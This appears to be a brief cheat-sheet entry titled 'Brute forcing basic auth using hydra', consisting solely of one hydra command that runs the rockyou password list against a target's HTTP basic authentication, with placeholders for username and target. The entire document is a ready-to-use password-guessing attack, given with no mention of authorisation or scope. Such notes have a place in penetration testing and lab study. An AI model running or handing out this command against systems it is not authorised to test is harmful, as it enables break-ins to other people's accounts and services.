# Brute forcing basic auth using hydra

```bash
hydra -l <username> -P /usr/share/wordlists/rockyou.txt http-get://<target>/
```
